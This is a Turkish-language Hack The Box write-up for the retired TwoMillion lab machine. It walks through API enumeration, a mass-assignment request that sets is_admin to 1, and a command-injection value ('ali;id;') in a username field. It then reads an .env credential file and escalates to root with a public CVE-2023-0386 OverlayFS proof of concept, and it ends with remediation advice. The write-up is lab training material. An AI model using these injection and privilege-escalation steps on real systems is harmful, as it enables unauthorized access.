---
layout: default
title: HTB - TwoMillion Writeup
---

# [HTB] TwoMillion — Makine Çözümü

| Özellik | Detay |
| :--- | :--- |
| **Platform** | Hack The Box (Retired) |
| **Hedef IP** | `10.129.x.x` |
| **İşletim Sistemi** | Linux |
| **Zorluk** | Easy |
| **Zafiyetler** | API Enumeration, Mass Assignment, Broken Access Control, Command Injection, CVE-2023-0386 (OverlayFS) |

---

## 1. Keşif ve Ağ Taraması (Reconnaissance)

OpenVPN bağlantısı kurulduktan sonra hedef sistemdeki açık portları ve servisleri tespit etmek için Nmap taraması gerçekleştirildi:

```bash
nmap -sC -sV -p- --min-rate 5000 -oN nmap_initial.txt TARGET_IP
```

Tarama sonucunda iki adet açık TCP portu tespit edildi:

* **22/tcp** — SSH
* **80/tcp** — HTTP (Web Uygulaması)

Web uygulamasına erişmek için hedef IP adresi `2million.htb` alan adıyla eşleştirildi ve `/etc/hosts` dosyasına eklendi.

---

## 2. Invite Code Mekanizmasının İncelenmesi

Web uygulamasına erişildiğinde kayıt olabilmek için bir davet kodu (Invite Code) gerektiği görüldü.

Tarayıcı geliştirici araçları üzerinden JavaScript dosyaları incelendi. `/js/inviteapi.min.js` dosyasında davet kodu oluşturma işlemiyle ilgili API uç noktaları tespit edildi.

Öncelikle aşağıdaki endpoint üzerinden davet kodunun nasıl oluşturulacağına ilişkin bilgi alındı:

```http
POST /api/v1/invite/how/to/generate
```

Dönen yanıtta ROT13 ile kodlanmış talimatlar bulundu. Kod çözüldükten sonra davet kodu oluşturmak için aşağıdaki endpoint kullanıldı:

```http
POST /api/v1/invite/generate
```

Üretilen Base64 kodu çözümlenerek kayıt işlemi tamamlandı ve kullanıcı hesabı oluşturuldu.

---

## 3. API Enumeration ve Yetki Yükseltme

Kayıt ve giriş işlemlerinden sonra uygulamanın API uç noktaları incelendi.

Özellikle aşağıdaki endpoint dikkat çekti:

```http
GET /api/v1/user/auth
```

Yanıtta kullanıcının giriş yaptığı ancak yönetici olmadığı görülüyordu:

```json
{
  "loggedin": true,
  "username": "ali",
  "is_admin": 0
}
```

Yönetici API uç noktaları da kontrol edildi:

```http
GET /api/v1/admin/auth
```

Bu aşamada yönetici ayarlarını güncelleyen endpoint incelendi:

```http
PUT /api/v1/admin/settings/update
```

İstek parametreleri üzerinde yapılan incelemede, kullanıcının kendi hesabına ait `is_admin` alanını değiştirebildiği tespit edildi.

İstek gövdesine aşağıdaki alan eklendi:

```json
{
  "is_admin": 1
}
```

Sunucu yanıtında kullanıcının yönetici yetkisinin `1` olarak güncellendiği görüldü. Bu durum **Mass Assignment** ve yetersiz yetkilendirme kontrolü (Broken Access Control) zafiyetlerine işaret etmektedir.

---

## 4. Command Injection ve İlk Komut Çalıştırma

Yönetici yetkisi elde edildikten sonra aşağıdaki endpoint incelendi:

```http
POST /api/v1/admin/vpn/generate
```

Endpoint'e gönderilen `username` parametresinin sunucu tarafında komut oluşturmak için kullanıldığı fark edildi.

Parametreye komut enjeksiyonu içeren bir değer gönderildi:

```json
{
  "username": "ali;id;"
}
```

Sunucudan alınan yanıt:

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Böylece uygulama sunucusunda **Command Injection** zafiyeti doğrulandı ve `www-data` kullanıcısı yetkileriyle komut çalıştırılabildi.

Çalışma dizinini ve kullanıcıyı doğrulamak için:

```bash
pwd
whoami
```

Ardından uygulamanın yapılandırma dosyası incelendi:

```bash
cat /var/www/html/.env
```

Dosyada veritabanı bağlantı bilgileriyle birlikte SSH erişiminde kullanılabilecek bir parola bulundu. Güvenlik nedeniyle bu parola writeup içerisinde paylaşılmamıştır.

---

## 5. SSH Erişimi (Initial Access)

Yapılandırma dosyasından elde edilen kimlik bilgileriyle SSH servisine bağlantı denendi:

```bash
ssh admin@TARGET_IP
```

Kimlik bilgilerinin geçerli olduğu doğrulandı ve `admin` kullanıcısı olarak sisteme erişim sağlandı.

İşletim sistemi ve çekirdek sürümünü incelemek için:

```bash
uname -a
```

Elde edilen çekirdek bilgileri, sistemdeki olası yerel yetki yükseltme zafiyetlerinin araştırılmasını sağladı.

---

## 6. Yetki Yükseltme (Privilege Escalation)

Sistemde yapılan incelemelerde Linux çekirdeğinin OverlayFS ile ilişkili **CVE-2023-0386** zafiyetine karşı savunmasız olduğu belirlendi.

Zafiyet, OverlayFS'in dosya sahipliği ve SetUID bitleri gibi dosya meta verilerini işlerken ortaya çıkan bir güvenlik probleminden yararlanmaktadır.

Kullanılan PoC:

[https://github.com/xkaneiki/CVE-2023-0386](https://github.com/xkaneiki/CVE-2023-0386)

Exploit dosyaları hedef makineye aktarıldı:

```bash
scp -r CVE-2023-0386 admin@TARGET_IP:/tmp/
```

Hedef makinede gerekli dosyalar derlendi:

```bash
cd /tmp/CVE-2023-0386
make all
```

Exploit iki ayrı SSH oturumu üzerinden çalıştırıldı.

**Birinci terminal:**

```bash
cd /tmp/CVE-2023-0386
./fuse ./ovlcap/lower ./gc
```

**İkinci terminal:**

```bash
cd /tmp/CVE-2023-0386
./exp
```

Exploit çıktısında mount işleminin başarılı olduğu ve yetki yükseltme işleminin tamamlandığı görüldü.

Bu aşamada OverlayFS kaynaklı **CVE-2023-0386** kullanılarak yerel yetki yükseltme gerçekleştirildi.

---

## 7. Güvenlik Önerileri (Remediation)

* **API Yetkilendirmesi:** Kullanıcıların yönetici ayarlarını değiştirmesi engellenmeli, her API isteğinde sunucu taraflı rol ve yetki kontrolü yapılmalıdır.
* **Mass Assignment Koruması:** Kullanıcıdan gelen isteklerde yalnızca izin verilen alanlar güncellenmeli; `is_admin` gibi kritik alanlar istemci girdisine açık bırakılmamalıdır.
* **Komut Enjeksiyonu Koruması:** Kullanıcı girdileri doğrudan sistem komutlarına eklenmemeli; mümkün olduğunda güvenli API'ler kullanılmalı ve girdiler doğrulanmalıdır.
* **Hassas Bilgilerin Korunması:** `.env` dosyası web kök dizininden erişilemeyecek şekilde korunmalı, dosya izinleri sınırlandırılmalı ve parolalar güvenli biçimde saklanmalıdır.
* **En Az Yetki İlkesi:** Web uygulaması ve servis hesapları yalnızca ihtiyaç duydukları izinlerle çalıştırılmalıdır.
* **Çekirdek Güncellemeleri:** CVE-2023-0386 zafiyetine karşı etkilenen Linux çekirdeği güncel ve yamalı bir sürüme yükseltilmelidir.

---

[&lt;- Ana Sayfaya Dön](../index.html)
